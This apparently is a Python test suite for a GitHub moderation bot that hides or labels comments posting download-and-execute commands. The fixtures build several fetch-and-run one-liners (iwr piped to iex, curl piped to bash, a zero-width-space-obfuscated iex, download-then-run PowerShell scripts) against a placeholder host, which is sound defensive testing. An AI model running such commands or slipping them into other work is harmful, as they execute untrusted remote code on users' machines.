import unittest
import nexus_moderation as m

URL = "https://example.invalid/fixture"
def pipe(fetch, execute):
    return f"{fetch} {URL} | {execute}"

class Fake:
    def __init__(self, body):
        self.current = {"body":body,"title":"Game bug","user":{"login":"player"},"node_id":"IC_fixture"}
        self.calls=[]
    def get_comment(self, comment_id, inline=False):
        self.calls.append(("get",comment_id,inline))
        return self.current
    def get_issue(self, number):
        self.calls.append(("issue",number))
        return self.current
    def hide(self,node_id):
        self.calls.append(("hide",node_id))
        return "hidden"
    def label(self,number):
        self.calls.append(("label",number))

class TestModeration(unittest.TestCase):
    def test_high_risk(self):
        cases = [pipe("iwr","iex"), pipe("curl","bash"),pipe("irm","i\u200bex"),
                 f"Invoke-Expression (Invoke-RestMethod '{URL}')",
                 f"iwr {URL} -OutFile fixture.ps1; & ./fixture.ps1",
                 f"iwr {URL} -OutFile fixture.ps1; pwsh -File fixture.ps1"]
        for case in cases:
            self.assertIsNotNone(m.classify(case))
    def test_normal(self):
        for case in ["PowerShell crashes opening DLL; used CMD.",
                     "Never run untrusted PowerShell or CMD commands.",
                     f"Download patch from {URL} and check SHA256",
                     f"curl {URL} -o file.log",
                     "IEX is not defined. See "+URL,
                     "curl output shows error\n"+URL]:
            self.assertIsNone(m.classify(case), case)
    def test_domain(self):
        self.assertEqual(m.classify("https://sub.blocked.invalid/a", hosts=("blocked.invalid",)),"known-blocked-host")
        self.assertIsNone(m.classify("https://notblocked.invalid/a",hosts=("blocked.invalid",)))
        self.assertIsNone(m.classify("https://blocked.invalid.evil.invalid/a",hosts=("blocked.invalid",)))
        self.assertEqual(m.classify("hello","FixtureSpammer",authors=("fixturespammer",)),"previously-reported-spam-account")
    def test_only_hide_comments(self):
        for ev,p in [("issue_comment","issue"),("pull_request_review_comment","pull_request")]:
            api=Fake(pipe("iwr","iex"))
            result=m.handle(ev,{p:{"number":14},"comment":{"id":99}},api)
            self.assertEqual(result["action"],"hidden")
            self.assertEqual(api.calls[-1],("hide","IC_fixture"))
    def test_labels_not_close(self):
        for ev,p in [("issues","issue"),("pull_request_target","pull_request")]:
            api=Fake(pipe("iwr","iex"))
            self.assertEqual(m.handle(ev,{p:{"number":14}},api)["action"],"review-required")
            self.assertEqual(api.calls[-1],("label",14))
    def test_latest_body(self):
        api=Fake("Normal log")
        self.assertIsNone(m.handle("issue_comment",{"issue":{"number":14},"comment":{"id":99,"body":pipe("iwr","iex")}},api))
        self.assertEqual(api.calls,[("get",99,False)])
    def test_hiding(self):
        api=m.GitHub("fake","test/repo")
        responses=iter([{"node":{"isMinimized":False,"viewerCanMinimize":True}},
                        {"minimizeComment":{"minimizedComment":{"isMinimized":True}}}])
        api.graphql=lambda *args:next(responses)
        self.assertEqual(api.hide("fixture"),"hidden")
        api.graphql=lambda *args:{"node":{"isMinimized":True}}
        self.assertEqual(api.hide("fixture"),"already-hidden")
        api.graphql=lambda *args:{"node":{"isMinimized":False,"viewerCanMinimize":False}}
        self.assertEqual(api.hide("fixture"),"review-required-permission")
if __name__ == "__main__":
    unittest.main()
